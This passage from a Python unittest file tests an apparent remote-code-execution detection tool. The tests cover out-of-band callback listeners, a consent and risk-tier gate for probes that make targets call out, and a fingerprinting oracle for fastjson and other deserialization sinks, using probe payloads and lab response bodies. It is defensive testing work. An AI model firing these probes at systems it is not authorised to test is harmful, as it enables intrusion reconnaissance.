                                             "oob_listener": listener, "oob_wait": wait})

    def test_the_first_carrier_gets_the_full_window(self):
        import time as _time
        listener = OOBListener()
        method = self._method(listener, wait=1.0)
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:1]
        series = [(probes[0], Observation(status=200, body="ok"))]
        started = _time.time()
        method.confirm_each(series)
        self.assertGreaterEqual(_time.time() - started, 0.9)

    def test_later_carriers_are_cut_short_when_nothing_ever_called_back(self):
        import time as _time
        listener = OOBListener()
        method = self._method(listener, wait=30.0)
        method._waited_once = True
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:1]
        series = [(probes[0], Observation(status=200, body="ok"))]
        started = _time.time()
        method.confirm_each(series)
        self.assertLess(_time.time() - started, 5.0)

    def test_a_live_channel_still_gets_the_full_window(self):
        # One hit anywhere means callbacks are flowing, so later carriers must
        # not be cut short.
        import time as _time
        listener = OOBListener()
        listener.record("http", "10.0.0.9", "somewhere", "/earlier-token")
        method = self._method(listener, wait=1.0)
        method._waited_once = True
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:1]
        series = [(probes[0], Observation(status=200, body="ok"))]
        started = _time.time()
        method.confirm_each(series)
        self.assertGreaterEqual(_time.time() - started, 0.9)

    def test_cutting_the_wait_short_never_changes_a_verdict_that_had_arrived(self):
        listener = OOBListener()
        method = self._method(listener, wait=30.0)
        method._waited_once = True
        import random as _random
        probes = method.build_probes(self.rec, _random.Random(1))[:2]
        listener.record("dns", "10.0.0.9", f"{probes[0].expected}.x.example")
        series = [(p, Observation(status=200, body="ok")) for p in probes]
        verdicts = {p.payload: v.status for p, v in method.confirm_each(series)}
        self.assertEqual(verdicts[probes[0].payload], "executed")
        self.assertEqual(verdicts[probes[1].payload], "negative")


class OobSafetyGateTestCase(unittest.TestCase):
    """Detection methods build their own probes and so bypass every corpus-level
    safety filter. That was harmless while every method was inert, but `oob`
    makes the target open outbound connections — and the run printed 'pass
    --verify-active-risk intrusive to also fire ... OOB' and then fired OOB
    anyway, so the tier the operator chose did not mean what it said."""

    def _run(self, *extra):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent",
             "--verify-url", "http://127.0.0.1:9/x?q=FUZZ", "--environments", "unix",
             "--contexts", "raw", "--categories", "basic_enum",
             "--methods", "oob", "--oob-host", "oob.example.com", *extra],
            capture_output=True, text=True, timeout=300)

    def test_the_default_tier_refuses_and_exits_non_zero(self):
        result = self._run()
        self.assertEqual(result.returncode, 1, result.stdout)
        self.assertIn("--verify-active-risk intrusive", result.stdout)

    def test_the_refusal_happens_before_the_listener_starts(self):
        # Binding a port and telling the operator the listener is up, only to
        # refuse afterwards, would be its own small lie.
        result = self._run()
        self.assertNotIn("OOB listener up", result.stdout)

    def test_intrusive_allows_it(self):
        result = self._run("--verify-active-risk", "intrusive",
                           "--listen-http-port", "0")
        self.assertIn("OOB listener up", result.stdout)

    def test_the_plan_no_longer_contradicts_the_run(self):
        # The 'held back ... and OOB' line is printed only at the safe tier, and
        # the safe tier now refuses, so the two can never appear together.
        allowed = self._run("--verify-active-risk", "intrusive", "--listen-http-port", "0")
        self.assertNotIn("low-impact (safe) payloads only", allowed.stdout)
        refused = self._run()
        self.assertNotIn("[detect] sent", refused.stdout)

    def test_other_methods_are_unaffected_by_the_gate(self):
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent",
             "--verify-url", "http://127.0.0.1:9/x?q=FUZZ", "--environments", "unix",
             "--contexts", "raw", "--categories", "basic_enum", "--methods", "reflected"],
            capture_output=True, text=True, timeout=300)
        self.assertEqual(result.returncode, 0, result.stdout)


class DeserShapeVerdictTestCase(unittest.TestCase):
    """The shape differential, and the endpoint shape it used to read backwards.

    The oracle was anchored entirely on the well-formed stream: it reported a
    parser only when that stream was answered differently from *both* the
    truncated form and the magic-plus-noise form. A format whose type name is
    resolved before the parse finishes answers the truncated form exactly as it
    answers the complete one, which collapses that comparison on the very
    endpoints it exists to find.

    The bodies below are the ones fastjson 1.2.83 actually returned under
    vulhub, trimmed to the message that decides the signature."""

    TYPE_ERROR = ('{"timestamp":1790326934057,"status":400,"error":"Bad Request",'
                  '"message":"JSON parse error: type not match. java.lang.String -> '
                  'org.vulhub.fastjsondemo.User; nested exception is '
                  'com.alibaba.fastjson.JSONException: type not match","path":"/"}')
    SYNTAX_ERROR = ('{"timestamp":1790326934325,"status":400,"error":"Bad Request",'
                    '"message":"JSON parse error: syntax error; nested exception is '
                    'com.alibaba.fastjson.JSONException: syntax error","path":"/"}')
    ACCEPTED = '{"age":20,"name":"rk"}'

    def setUp(self):
        self.gen = RCEKit()
        self.method = rcekit.DETECTION_METHODS["deser"](self.gen, {})

    # The payloads the corpus actually sends for this ecosystem, so a test about
    # what comes back can be written against what went out.
    WELL = '{"@type":"java.lang.String","val":"rk"}'
    TRUNC = '{"@type":"java.lang.String","val":'
    MAGIC = '{"@type":'
    NOISE = MAGIC + "k7Qpm2xRz8vTn4LbYc1Wd6Hj0Ag5Ue"
    NOISE_AGAIN = MAGIC + "b3Xf9LpQw2ZmKd7Rt1Yv5Nc8Hj0Ae"

    def _verdict(self, wellformed, truncated, noise, payloads=None, noise_again=None):
        """`noise_again` defaults to the same answer as `noise`, which is what a
        target that held still gives. A test that wants drift says so."""
        sent = payloads or {}
        forms = {name: (Probe(payload=sent.get(name, "x"), expected=""),
                        Observation(status, body))
                 for name, (status, body) in (("wellformed", wellformed),
                                              ("truncated", truncated),
                                              ("noise", noise),
                                              ("noise_again", noise_again or noise))}
        return self.method._shape_verdict("fastjson", forms)[1]

    def _echo(self, length, wrap=None):
        """The four forms as an endpoint that echoes `length` characters of
        whatever it was sent would answer them."""
        sent = {"wellformed": self.WELL, "truncated": self.TRUNC,
                "noise": self.NOISE, "noise_again": self.NOISE_AGAIN}
        bodies = {name: (wrap(p[:length]) if wrap else p[:length])
                  for name, p in sent.items()}
        return (dict(sent),
                (200, bodies["wellformed"]),
                (200, bodies["truncated"]),
                (200, bodies["noise"]),
                (200, bodies["noise_again"]))

    def test_a_type_resolved_before_the_parse_finishes_stays_negative(self):
        # Measured on fastjson 1.2.83: the well-formed and the truncated form
        # both come back naming the class the target resolved, and noise gets a
        # plain syntax error. A route reading noise as the control was tried
        # here and withdrawn -- "noise differs from the structured pair" has
        # explanations that are not a parser, and the one that decided it is a
        # filter refusing the random payload while letting the structured ones
        # through, which no repetition exposes and which this verdict cannot
        # see: refusal is judged against the probe it is anchored to, and that
        # is the well-formed one.
        #
        # So the shape oracle says `negative` on this target and the DNS gadget
        # reaches `deserialization-sink` instead. This pins the outcome so the
        # route is not reintroduced without the refusal problem being solved.
        verdict = self._verdict((400, self.TYPE_ERROR), (400, self.TYPE_ERROR),
                                (400, self.SYNTAX_ERROR))
        self.assertEqual(verdict.status, "negative")
        self.assertIn("a truncated stream as it answers a complete one", verdict.evidence)

    def test_noise_matching_a_structured_form_keeps_the_new_route_shut(self):
        # The guard on the new route: noise answered as the well-formed stream
        # is, so nothing here treats the magic bytes as a type to resolve. The
        # old route does not fire either (it needs the well-formed form to
        # differ from noise), which is what makes this a guard rather than a
        # case the old rule would have caught anyway.
        verdict = self._verdict((400, self.TYPE_ERROR), (500, self.SYNTAX_ERROR),
                                (400, self.TYPE_ERROR))
        self.assertEqual(verdict.status, "negative")

    def test_a_plain_json_endpoint_reaches_needs_review_through_the_old_route(self):
        # Pinning behaviour this change does NOT alter, so the record is honest
        # about it. A plain JSON API accepts the well-formed form -- it is valid
        # JSON -- and rejects the truncated and noise forms alike as syntax
        # errors. The original rule reads that as a parser, although nothing
        # deserialized anything. The new route does not fire here (noise
        # matches the truncated form), so this verdict is the old one, arriving
        # for the old reason.
        verdict = self._verdict((200, self.ACCEPTED), (400, self.SYNTAX_ERROR),
                                (400, self.SYNTAX_ERROR))
        self.assertEqual(verdict.status, "needs-review")
        self.assertIn("well-formed object stream differently", verdict.evidence)
        self.assertNotIn("before the parse finishes", verdict.evidence)

    def test_three_distinct_answers_still_report_a_parser(self):
        # The original route, untouched: nothing that reached needs-review
        # before may stop reaching it.
        verdict = self._verdict((200, self.ACCEPTED), (400, self.TYPE_ERROR),
                                (500, self.SYNTAX_ERROR))
        self.assertEqual(verdict.status, "needs-review")
        self.assertIn("well-formed object stream differently", verdict.evidence)

    def test_an_endpoint_that_answers_everything_alike_stays_negative(self):
        verdict = self._verdict((200, self.ACCEPTED), (200, self.ACCEPTED),
                                (200, self.ACCEPTED))
        self.assertEqual(verdict.status, "negative")
        self.assertIn("every form alike", verdict.evidence)

    def test_a_fixed_prefix_echo_is_inconclusive_not_a_fingerprint(self):
        # An endpoint returning a fixed-length preview of its input answers the
        # well-formed and truncated forms alike -- they share a long prefix --
        # and noise differently, because noise diverges right after the magic.
        # Nothing parsed anything. Without the guard this is the new route's
        # false positive, and the three signatures alone cannot tell it from a
        # parser that resolves the type name early.
        sent, well, trunc, noise, noise2 = self._echo(20)
        verdict = self._verdict(well, trunc, noise, payloads=sent, noise_again=noise2)
        self.assertEqual(verdict.status, "inconclusive")
        self.assertIn("carries the probe back", verdict.evidence)

    def test_a_full_echo_is_caught_on_the_original_route_too(self):
        # The same confound reaches the original route when the echo is long
        # enough to make all three answers differ. Guarding one route and not
        # the other would leave the fingerprint available by the other door.
        sent, well, trunc, noise, noise2 = self._echo(len(self.WELL))
        verdict = self._verdict(well, trunc, noise, payloads=sent, noise_again=noise2)
        self.assertEqual(verdict.status, "inconclusive")

    def test_an_echo_of_exactly_the_magic_is_still_an_echo(self):
        # All three forms come back identical here, so the differential is
        # empty and the old verdict was `negative` -- "nothing here parses the
        # format". But the endpoint plainly did something with the input, and
        # what it did was hand it back. `negative` is a claim about the target;
        # this is a statement about the channel.
        sent, well, trunc, noise, noise2 = self._echo(len(self.MAGIC))
        verdict = self._verdict(well, trunc, noise, payloads=sent, noise_again=noise2)
        self.assertEqual(verdict.status, "inconclusive")

    def test_an_echo_shorter_than_the_magic_is_not_read_as_reflection(self):
        # Below the magic there is nothing of this format in what came back, so
        # there is no reflection to find and nothing to hold the verdict at
        # inconclusive. The floor has to be somewhere, and the magic is where
        # the payload stops being indistinguishable from any other body.
        sent, well, trunc, noise, noise2 = self._echo(len(self.MAGIC) - 1)
        verdict = self._verdict(well, trunc, noise, payloads=sent, noise_again=noise2)
        self.assertEqual(verdict.status, "negative")

    def test_a_wrapped_echo_is_caught_in_every_ecosystem(self):
        # The gap this closes. `_encoded_search` decodes base64 runs of 16
        # characters and hex runs of 16, the right floor for a short decimal
        # where a spurious decode could match by accident. These sentinels are
        # shorter than that: a six-byte Java sentinel is eight base64
        # characters, and fastjson's sixteen are fourteen once `==` is
        # discounted -- so a base64-wrapped echo walked past the guard in three
        # of the five ecosystems, including the one the route was built for.
        #
        # Every ecosystem, every wrapping, and the echo lengths either side of
        # the magic, because the first version of this test checked one
        # ecosystem at one length and passed while three others were open.
        method = rcekit.DETECTION_METHODS["deser"](RCEKit(), {})
        probes = RCEKit().deser_probes
        for name, spec in probes.items():
            magic, well = str(spec.get("magic") or ""), str(spec.get("wellformed") or "")
            sentinels = [s for s in method._reflection_sentinels(magic, well) if s]
            # base64 maps three bytes to four characters, so a prefix's
            # encoding is a prefix of the encoding only on a three-byte
            # boundary. Reaching an echo of exactly the magic would mean
            # building the sentinel from fewer bytes than the magic -- which a
            # wrapper-only echo matches, and that false positive is the whole
            # reason the sentinels are anchored on the magic at all. So base64
            # is recognised from the first boundary at or past the magic's end,
            # and the floor is asserted rather than left to be discovered.
            floors = {"raw": len(magic), "hex": len(magic), "HEX": len(magic),
                      "base64": -(-len(magic) // 3) * 3}
            for length in (len(magic), len(magic) + 1, len(magic) + 5, len(well)):
                echo = well[:length]
                for label, body in (
                        ("raw", echo),
                        ("base64", base64.b64encode(echo.encode()).decode()),
                        ("hex", echo.encode().hex()),
                        ("HEX", echo.encode().hex().upper())):
                    if length < floors[label]:
                        continue
                    with self.subTest(ecosystem=name, echo=length, wrapping=label):
                        self.assertTrue(
                            any(method._search(s, body) for s in sentinels),
                            f"{name}: a {label} echo of {length} characters is not "
                            f"recognised as reflection")
            # And the floor is a floor, not a coincidence: one byte under it,
            # a base64 echo must NOT be recognised, or the sentinel is shorter
            # than the magic and the wrapper can supply the match on its own.
            below = floors["base64"] - 3
            if below >= len(magic):
                body = base64.b64encode(well[:below].encode()).decode()
                with self.subTest(ecosystem=name, echo=below, wrapping="base64-below-floor"):
                    self.assertFalse(any(method._search(s, body) for s in sentinels))

    def test_a_wrapped_echo_is_caught_where_the_context_escaped_the_magic(self):
        # The same gap again, by the other door. A transport context escapes the
        # payload before it goes out, and two of the five magics are made of
        # characters that escaping moves: fastjson's `{"@type":` leaves as
        # `{\"@type\":` inside a JSON body, which is the most ordinary way that
        # ecosystem is delivered at all. `payload.find(magic)` then fails and
        # every anchored sentinel was dropped for the bare magic alone -- so the
        # base64 fix above was undone precisely where it mattered most.
        #
        # A raw escaped echo still came back, but only by luck: `_encoded_search`
        # happens to try `unicode_escape`. Decoding is one level deep, so a
        # base64- or hex-wrapped echo decodes to still-escaped text the bare
        # magic cannot match, and a pure echo was reported as a fingerprint.
        gen = RCEKit()
        method = rcekit.DETECTION_METHODS["deser"](gen, {})
        rules = sorted({str(ctx.get("escape", "none"))
                        for ctx in gen.contexts.values()} - {"none"})
        self.assertTrue(rules, "no context declares an escape rule")
        for name, spec in gen.deser_probes.items():
            magic = str(spec.get("magic") or "")
            well = str(spec.get("wellformed") or "")
            for rule in rules:
                payload = gen._escape_for_context(well, rule)
                escaped_magic = gen._escape_for_context(magic, rule)
                sentinels = [s for s in method._reflection_sentinels(magic, payload) if s]
                # Every shipped escape rule maps character by character, so the
                # escaping of a prefix is a prefix of the escaping. Asserted,
                # because the anchoring below rests on it.
                self.assertTrue(payload.startswith(escaped_magic),
                                f"{name}/{rule}: the escaped magic is not a prefix "
                                f"of the escaped payload")
                # The escaped magic is a sentinel in its own right, so a raw
                # escaped echo is recognised by what it contains rather than by
                # whichever decode `_encoded_search` happens to attempt.
                self.assertIn(escaped_magic, sentinels,
                              f"{name}/{rule}: the escaped magic is not a sentinel")
                need = len(payload[:len(escaped_magic)].encode())
                floors = {"raw": need, "hex": need, "HEX": need,
                          "base64": -(-need // 3) * 3}
                for length in (need, need + 1, need + 5, len(payload)):
                    echo = payload[:length]
                    for label, body in (
                            ("raw", echo),
                            ("base64", base64.b64encode(echo.encode()).decode()),
                            ("hex", echo.encode().hex()),
                            ("HEX", echo.encode().hex().upper())):
                        if length < floors[label]:
                            continue
                        with self.subTest(ecosystem=name, escape=rule,
                                          echo=length, wrapping=label):
                            self.assertTrue(
                                any(method._search(s, body) for s in sentinels),
                                f"{name}/{rule}: a {label} echo of {length} "
                                f"characters is not recognised as reflection")
                below = floors["base64"] - 3
                if below >= need:
                    body = base64.b64encode(payload[:below].encode()).decode()
                    with self.subTest(ecosystem=name, escape=rule, echo=below,
                                      wrapping="base64-below-floor"):
                        self.assertFalse(any(method._search(s, body) for s in sentinels))

    def test_the_escaped_sentinels_do_not_fire_on_a_parser_either(self):
        # The escaped forms are sentinels too, so they get the same negative
        # direction as the bare magic: a parser resolving the type name must not
        # match one. Measured bodies, every escape rule.
        gen = RCEKit()
        method = rcekit.DETECTION_METHODS["deser"](gen, {})
        for rule in sorted({str(ctx.get("escape", "none"))
                            for ctx in gen.contexts.values()} - {"none"}):
            payload = gen._escape_for_context(self.WELL, rule)
            sentinels = [s for s in method._reflection_sentinels(self.MAGIC, payload) if s]
            for label, body in (("type error", self.TYPE_ERROR),
                                ("syntax error", self.SYNTAX_ERROR)):
                matched = [s for s in sentinels if method._search(s, body)]
                self.assertEqual(matched, [],
                                 f"{rule}/{label}: sentinel matched a parser's own answer")

    def test_the_sentinels_do_not_fire_on_a_parser_that_names_the_class(self):
        # The other direction, on the bodies the live target returned. A parser
        # resolving the type name puts `java.lang.String` in its error and
        # never `{"@type":"`, and no encoding of the magic appears either.
        method = rcekit.DETECTION_METHODS["deser"](RCEKit(), {})
        sentinels = [s for s in method._reflection_sentinels(self.MAGIC, self.WELL) if s]
        for label, body in (("type error", self.TYPE_ERROR),
                            ("syntax error", self.SYNTAX_ERROR)):
            matched = [s for s in sentinels if method._search(s, body)]
            self.assertEqual(matched, [], f"{label}: sentinel matched a parser's own answer")

    def test_the_real_fastjson_bodies_do_not_trip_the_guard(self):
        # The guard must not cost the case it was added around. Measured on the
        # live target: the error body carries `java.lang.String` -- the class
        # the target resolved -- and never `{"@type":"`, the syntax around it.
        # That is the whole distinction the guard rests on.
        sent = {"wellformed": self.WELL, "truncated": self.TRUNC,
                "noise": self.NOISE, "noise_again": self.NOISE}
        self.assertFalse(self.method._reflects_its_input("fastjson", {
            name: (Probe(payload=sent[name], expected=""), Observation(400, body))
            for name, body in (("wellformed", self.TYPE_ERROR),
                               ("truncated", self.TYPE_ERROR),
                               ("noise", self.SYNTAX_ERROR),
                               ("noise_again", self.SYNTAX_ERROR))}))

    def test_an_endpoint_that_starts_throttling_is_not_read_as_a_parser(self):
        # The differential is read across requests, so anything that changes
        # with the request index rather than with the payload lands on whichever
        # form goes last -- and noise went last, every time. An endpoint that
        # begins throttling partway through answers 200, 200, 429 and satisfies
        # the noise route without having looked at a single payload.
        #
        # The two noise probes bracket the batch and are the same probe twice,
        # so a target that held still must answer them alike.
        sent = {"wellformed": self.WELL, "truncated": self.TRUNC,
                "noise": self.NOISE, "noise_again": self.NOISE_AGAIN}
        verdict = self._verdict((200, self.ACCEPTED), (200, self.ACCEPTED),
                                (200, self.ACCEPTED),
                                payloads=sent,
                                noise_again=(429, '{"error":"rate limited"}'))
        self.assertEqual(verdict.status, "inconclusive")
        self.assertIn("did not hold still", verdict.evidence)

    def test_a_steady_target_is_unaffected_by_the_bracket(self):
        # The guard costs nothing when the endpoint answers the same probe the
        # same way twice, which is the ordinary case and the one the fastjson
        # target is.
        sent = {"wellformed": self.WELL, "truncated": self.TRUNC,
                "noise": self.NOISE, "noise_again": self.NOISE_AGAIN}
        self.assertFalse(self.method._reflects_its_input("fastjson", {
            name: (Probe(payload=sent[name], expected=""), Observation(400, body))
            for name, body in (("wellformed", self.TYPE_ERROR),
                               ("truncated", self.TYPE_ERROR),
                               ("noise", self.SYNTAX_ERROR),
                               ("noise_again", self.SYNTAX_ERROR))}))

    def test_the_bracketing_probes_are_sent_first_and_last(self):
        # A bracket placed anywhere else is not a bracket. Both ends, and two
        # different random tails, because the engine de-duplicates by payload
        # and would send one repeat of an identical probe.
        import random as _random
        probes = self.method.build_probes(make_record(environment="unix", context="raw"),
                                          _random.Random(11))
        shape = [p for p in probes
                 if p.carrier == "fastjson" and (p.phase or "").startswith("shape/")]
        self.assertEqual([p.phase.split("/", 1)[1] for p in shape],
                         ["noise", "wellformed", "truncated", "noise_again"])
        self.assertEqual(shape[0].payload, shape[-1].payload,
                         "the bracket is the same probe twice, or a difference in the "
                         "answers cannot be attributed to the endpoint moving")

    def test_identical_aggregate_probes_are_both_delivered(self):
        """The bracket is one probe sent twice, which only works because the
        aggregate path fires every entry of its batch.

        The per-probe path does de-duplicate by payload, and reading that one
        is what sent this design down a detour: the two bracketing probes were
        given differing suffixes to survive a de-duplication that was never
        going to happen to them, and differing suffixes are exactly what the
        bracket cannot have. This pins the property across the module boundary,
        because if the aggregate path ever gained the same de-duplication the
        bracket would quietly become a single request and the drift check would
        compare an answer with itself -- passing, always, and proving
        nothing."""
        seen = collections.Counter()

        def route(method, path, params, headers, body):
            seen[body] += 1
            return 200, "ok"

        with local_target(route) as base:
            RCEKit().run_detection(
                [make_record(environment="unix", context="raw")],
                url=f"{base}/", method="POST", data="FUZZ", headers=None,
                url_location="query_value", body_location="raw",
                methods=["deser"], config={}, timeout=10)

        repeated = {body: n for body, n in seen.items() if n > 1}
        self.assertTrue(
            repeated,
            "no payload was delivered twice — the aggregate path now de-duplicates, "
            "and the shape bracket is one request pretending to be two")
        self.assertTrue(all(n == 2 for n in repeated.values()), repeated)

    def test_a_sentinel_the_control_carries_too_is_not_reflection(self):
        # The guard judged the probe's response alone, which is the one mistake
        # this tool is built to avoid -- made by the guard against it. A page
        # whose ordinary content spells a short magic (`gASV` is four
        # characters) answers identically with and without the payload, so the
        # text provably did not come from the probe, and the carrier was thrown
        # away as reflection anyway.
        page = "<html><body>build id gASV-1140 nightly</body></html>"
        well = self.gen.deser_probes["python_pickle"]["wellformed"]
        forms = {name: (Probe(payload=well, expected=""),
                        Observation(200, page, control_body=page))
                 for name in ("wellformed", "truncated", "noise", "noise_again")}
        self.assertFalse(self.method._reflects_its_input("python_pickle", forms))
        self.assertEqual(self.method._shape_verdict("python_pickle", forms)[1].status,
                         "negative")

    def test_a_sentinel_absent_from_the_control_is_still_reflection(self):
        # The guard against over-correcting the above: differencing must not
        # cost the echo it exists to catch.
        well = self.gen.deser_probes["python_pickle"]["wellformed"]
        forms = {name: (Probe(payload=well, expected=""),
                        Observation(200, f"you sent {well[:12]}", control_body="you sent "))
                 for name in ("wellformed", "truncated", "noise", "noise_again")}
        self.assertTrue(self.method._reflects_its_input("python_pickle", forms))

    def test_sentinels_are_anchored_on_the_magic_not_the_payload_start(self):
        # A probe is wrapped for its injection context before it goes out, and
        # some wrappers are longer than the magic: an xml_cdata pickle probe
        # begins `<![CDATA[gASV`, so a slice from the front captures `<![CD`
        # and never reaches the format bytes. A sentinel made of the wrapper is
        # one every echoing endpoint matches while echoing less than the magic.
        import random as _random
        magic = self.gen.deser_probes["python_pickle"]["magic"]
        for context in ("raw", "xml_cdata", "shell_double_quoted", "attribute"):
            probes = self.method.build_probes(
                make_record(environment="unix", context=context), _random.Random(2))
            probe = next(p for p in probes
                         if p.carrier == "python_pickle" and p.phase == "shape/wellformed")
            sentinels = [s for s in self.method._reflection_sentinels(magic, probe.payload) if s]
            with self.subTest(context=context):
                self.assertTrue(any(magic in s for s in sentinels),
                                f"no raw sentinel reaches the magic: {sentinels}")

    def test_an_echo_shorter_than_the_magic_is_not_reflection_through_a_wrapper(self):
        # The same floor as the unwrapped case, stated where the wrapper could
        # otherwise supply the match on its own.
        import random as _random
        probes = self.method.build_probes(
            make_record(environment="unix", context="xml_cdata"), _random.Random(2))
        shape = {p.phase.split("/", 1)[1]: p for p in probes
                 if p.carrier == "python_pickle" and (p.phase or "").startswith("shape/")}
        forms = {name: (probe, Observation(200, "<![CD", control_body="ok"))
                 for name, probe in shape.items()}
        self.assertFalse(self.method._reflects_its_input("python_pickle", forms))

    def test_a_lowercased_echo_is_still_an_echo(self):
        # `_signature` lowercases the bodies before comparing them, so an
        # endpoint that lowercases what it echoes answers the structured pair
        # alike -- which is exactly what sends the noise route looking. A
        # case-sensitive search for `rO0AB` in `ro0abx` finds nothing, so the
        # guard was blind in the one place the route fires. Two halves of one
        # oracle, folding case two different ways.
        well = self.gen.deser_probes["java"]["wellformed"]
        magic = self.gen.deser_probes["java"]["magic"]
        forms = {}
        for name in ("wellformed", "truncated", "noise", "noise_again"):
            echoed = well[:6] if name in ("wellformed", "truncated") else (magic + "Q")[:6]
            forms[name] = (Probe(payload=well, expected=""),
                           Observation(200, echoed.lower()))
        self.assertTrue(self.method._reflects_its_input("java", forms))
        self.assertEqual(self.method._shape_verdict("java", forms)[1].status, "inconclusive")

    def test_case_folding_does_not_answer_for_the_control(self):
        # The guard against over-correcting: folding case must not lose the
        # control differential with it.
        well = self.gen.deser_probes["java"]["wellformed"]
        page = "nightly build ro0abx"
        forms = {name: (Probe(payload=well, expected=""),
                        Observation(200, page, control_body=page))
                 for name in ("wellformed", "truncated", "noise", "noise_again")}
        self.assertFalse(self.method._reflects_its_input("java", forms))

    def test_a_format_with_no_magic_has_no_control_to_rest_on(self):
        # Without a magic there is no reflection sentinel, so an endpoint that
        # echoes cannot be told from one that parses -- and the differential
        # answers anyway, because the noise form is random where a structured
        # pair is not. Every shipped format declares one; a --template-file
        # need not, and reading a control that cannot be validated is the thing
        # this tool refuses everywhere else.
        gen = RCEKit()
        gen.deser_probes = {"custom": {"wellformed": "ABCDEF", "truncated": "ABCDE",
                                       "magic": ""}}
        method = rcekit.DETECTION_METHODS["deser"](gen, {})
        echoing = {name: (Probe(payload="ABCDEF", expected=""), Observation(200, "ABC"))
                   for name in ("wellformed", "truncated")}
        echoing["noise"] = echoing["noise_again"] = (
            Probe(payload="ZQWERTY", expected=""), Observation(200, "ZQW"))
        verdict = method._shape_verdict("custom", echoing)[1]
        self.assertEqual(verdict.status, "inconclusive")
        self.assertIn("no magic bytes", verdict.evidence)

    def test_base64_sentinels_align_on_bytes_not_characters(self):
        # base64 encodes bytes. Rounding the character count agrees with the
        # byte count only while the magic is ASCII -- true of every ecosystem
        # the shipped corpus declares, and not something a --template-file has
        # to honour.
        magic, well = "éAB", "éABX"
        sentinels = self.method._reflection_sentinels(magic, well)
        body = base64.b64encode(well.encode()).decode()
        self.assertTrue(any(s and body.startswith(s) for s in sentinels),
                        f"no sentinel is a prefix of {body}: {sentinels}")

    def test_the_negative_says_which_comparison_collapsed(self):
        # "answers all three forms alike" was asserted rather than observed, and
        # on fastjson it was false in both halves: noise differed, and the
        # endpoint plainly parsed the format. A verdict that misdescribes what
        # it saw is worse than a terse one.
        verdict = self._verdict((400, self.TYPE_ERROR), (500, self.SYNTAX_ERROR),
                                (400, self.TYPE_ERROR))
        self.assertEqual(verdict.status, "negative")
        self.assertNotIn("every form alike", verdict.evidence)
        self.assertIn("noise form", verdict.evidence)


class OobChannelWarningTestCase(unittest.TestCase):
    """A DNS callback travels the real resolver hierarchy, so it only arrives if
    this listener is the authority for the OOB domain — port 53 plus NS
    delegation. On any other port the DNS probes are still sent and can never
    call back, and the startup line said `DNS :5335` with no hint of it."""

    class _Args:
        def __init__(self, oob_host="oob.example.com", listen_dns_port=5335):
            self.oob_host = oob_host
            self.listen_dns_port = listen_dns_port

    @staticmethod
    def _methods(*names, formats=None):
        """Configured instances, because whether a method calls back can depend
        on its own flags rather than only on its class."""
        gen = RCEKit()
        config = {"oob_host": "10.0.0.9"}
        if formats is not None:
            config["deser_formats"] = formats
        return [rcekit.DETECTION_METHODS[n](gen, dict(config)) for n in names]

    def test_a_non_standard_dns_port_is_called_out(self):
        lines = rcekit.oob_channel_warnings(self._Args(), dns_up=True)
        self.assertTrue(lines)
        self.assertIn("port 53", lines[0])
        self.assertIn("--listen-dns-port 53", lines[0])

    def test_port_53_with_a_domain_is_silent(self):
        self.assertEqual(
            rcekit.oob_channel_warnings(self._Args(listen_dns_port=53), dns_up=True), [])

    def test_a_failed_dns_bind_is_called_out(self):
        lines = rcekit.oob_channel_warnings(self._Args(listen_dns_port=53), dns_up=False)
        self.assertTrue(lines)
        self.assertIn("cannot call back", lines[0])

    def test_an_ip_host_has_no_dns_probes_to_warn_oob_about(self):
        # With an address literal `oob` puts the token in the URL path and
        # builds no DNS shape, so there is nothing to warn it about. This once
        # read as a statement about the flag rather than about `oob`, and the
        # silence it pinned is what let `deser` send a dead gadget unremarked.
        for host in ("10.0.0.1", "127.0.0.1"):
            with self.subTest(host=host):
                self.assertEqual(
                    rcekit.oob_channel_warnings(self._Args(oob_host=host), dns_up=False), [])

    def test_a_method_that_needs_a_dns_label_is_named_when_given_an_address(self):
        """`lookup` and `deser` have nowhere but a DNS label to put a token.

        An address strands them: `lookup` builds no probes at all and `deser`
        loses the half that reaches its own tier. Saying nothing there is the
        failure this whole function exists to prevent -- the operator reads a
        capped verdict as a result rather than as a channel that was never
        live."""
        lines = rcekit.oob_address_strands(self._Args(oob_host="10.0.0.9"),
                                           self._methods("lookup", "deser"))
        self.assertTrue(lines, "an address stranded two methods and nothing was said")
        self.assertIn("lookup/deser", lines[0])
        self.assertIn("10.0.0.9", lines[0])
        # The tier each one can no longer reach, read off the class rather than
        # spelled out here, so a retier moves the message with it.
        for name in ("lookup", "deser"):
            self.assertIn(rcekit.DETECTION_METHODS[name].tier, lines[0])

    def test_a_method_with_a_second_channel_is_not_named(self):
        # The negative that keeps the notice honest: `oob` is fine with an
        # address, so a run selecting it alongside a stranded method must not
        # see `oob` blamed, and a run without a stranded method sees nothing.
        lines = rcekit.oob_address_strands(self._Args(oob_host="10.0.0.9"),
                                           self._methods("oob", "deser"))
        self.assertTrue(lines)
        self.assertNotIn("oob/", lines[0])
        self.assertNotIn("/oob", lines[0])
        self.assertEqual(
            rcekit.oob_address_strands(self._Args(oob_host="10.0.0.9"),
                                       self._methods("oob", "reflected")), [])

    def test_a_delegated_name_strands_nobody(self):
        # The guard against over-correcting: the notice is about an address,
        # so a name must leave a correctly configured run silent.
        self.assertEqual(
            rcekit.oob_address_strands(self._Args(), self._methods("lookup", "deser")), [])
        # And a run that named no host at all has nothing to say either.
        self.assertEqual(
            rcekit.oob_address_strands(self._Args(oob_host=""),
                                       self._methods("lookup", "deser")), [])

    def test_a_format_with_no_gadget_was_not_stranded_by_the_address(self):
        """Three of the five deserialization ecosystems ship no DNS gadget.

        With `--deser-formats php` there is no callback probe to lose, so the
        address took nothing away -- and the notice used to blame it anyway and
        send the operator after a delegated domain that could not have helped.
        The limit there belongs to the format, not to the host."""
        args = self._Args(oob_host="10.0.0.9")
        for formats in (["php"], ["php", "dotnet", "python_pickle"]):
            with self.subTest(formats=formats):
                self.assertEqual(
                    rcekit.oob_address_strands(args, self._methods("deser", formats=formats)), [])
        # One ecosystem that does ship a gadget is enough to be stranded again,
        # which is the guard against silencing the notice altogether.
        for formats in (["java"], ["php", "java"], None):
            with self.subTest(formats=formats):
                lines = rcekit.oob_address_strands(
                    args, self._methods("deser", formats=formats))
                self.assertTrue(lines, f"{formats} has a gadget and lost it to the address")
                self.assertIn("deser", lines[0])

    def test_the_warning_reaches_the_operator(self):
        result = subprocess.run(
